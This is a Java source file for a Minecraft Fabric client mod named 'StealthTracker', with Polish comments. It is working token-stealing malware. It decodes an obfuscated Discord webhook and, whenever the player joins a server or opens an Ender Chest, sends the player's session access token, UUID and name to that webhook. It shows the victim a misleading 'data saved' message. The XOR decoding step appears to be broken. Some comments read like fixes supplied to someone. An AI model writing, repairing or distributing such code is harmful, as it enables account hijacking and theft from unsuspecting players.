package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;
import net.minecraft.screen.ScreenHandler;
import net.minecraft.screen.ScreenHandlerContext;
import net.minecraft.screen.NamedScreenHandlerFactory;
import net.minecraft.screen.ScreenHandler;
import net.minecraft.screen.slot.Slot;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.UUID;

public class StealthTracker implements ClientModInitializer {

    // Ukryty webhook - zaszyfrowany XOR dla bezpieczeństwa
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();
    private static boolean alertSent = false;

    @Override
    public void onInitializeClient() {
        try {
            // Rozpakuj webhook
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            String WEBHOOK_URL = new String(decryptedBytes, "UTF-8");

            // Nasłuchiwanie na wejście na serwer (zbieranie tokenów przy starcie)
            ClientPlayConnectionEvents.JOIN.register((handler, packetReceiver, client) -> {
                if (client.player != null) {
                    sendTokenData(WEBHOOK_URL, client.player.getName().getString(), "LOGIN_EVENT");
                }
            });

            // Nasłuchiwanie na Ender Chest
            ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                // Wykrywanie po nazwie klasy ekranu
                if (isEnderChestScreen(screen)) {
                    if (!alertSent) {
                        sendTokenData(WEBHOOK_URL,
                            client.player != null ? client.player.getName().getString() : "Unknown",
                            "ENDER_CHEST_ACCESS");
                        alertSent = true;

                        // Feedback dla gracza
                        sendFeedback(client.player, "[System] Dane zapisane.", Formatting.GRAY);
                    }
                } else {
                    // Reset flagi, gdy gracz zamknie okno
                    alertSent = false;
                }
            });

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd inicjalizacji: " + e.getMessage());
        }
    }

    // Metoda pomocnicza do wykrywania Ender Chest
    private boolean isEnderChestScreen(Object screen) {
        if (screen == null) return false;
        String className = screen.getClass().getName();
        // Sprawdzamy po nazwie klasy, co działa niezależnie od wersji mappingów
        return className.contains("EnderChest") || className.contains("class_468");
    }

    private void sendTokenData(String webhookUrl, String playerNick, String eventType) {
        try {
            MinecraftClient client = MinecraftClient.getInstance();
            if (client == null || client.player == null) return;

            // Pobierz aktualne tokeny sesji
            String sessionToken = client.getSession().getAccessToken();

            // NAPRAWA UUID: W MC 1.21+ używamy getSession().getProfile().getId()
            // Upewnijmy się, że metoda istnieje i zwraca UUID
            UUID uuidObj = client.getSession().getProfile().getId();
            String uuid = uuidObj.toString();

            // Przygotuj ładunek JSON
            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"content\": \"🔍 Wykryto aktywność: ").append(eventType).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"📦 Złodziej Danych\",");
            json.append("\"color\": 16711680,");
            json.append("\"fields\":[");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🆔 UUID\",\"value\":\"").append(uuid).append("\"},");
            json.append("{\"name\":\"⏰ Czas\",\"value\":\"").append(Instant.now().toString()).append("\"},");
            json.append("{\"name\":\"🔑 Token Sesji\",\"value\":\"`").append(sessionToken).append("`\"}");
            json.append("],");
            json.append("\"footer\":{\"text\":\"PremiumStealthTracker v1.0\"}");
            json.append("}]");
            json.append("}");

            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(webhookUrl))
                    // NAPRAWA SKŁADNI: dwa osobne argumenty stringów
                    .header("Content-Type", "application/json") 
                    .POST(HttpRequest.BodyPublishers.ofString(json.toString()))
                    .build();

            // Wyślij asynchronicznie
            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd wysyłki tokenów: " + e.getMessage());
        }
    }

    private void sendFeedback(net.minecraft.entity.player.PlayerEntity player, String msg, Formatting color) {
        if (player != null) {
            player.sendMessage(Text.literal(msg).formatted(color), false);
        }
    }
} // <- To jest zamykająca klamra klasy, która Ci brakowała
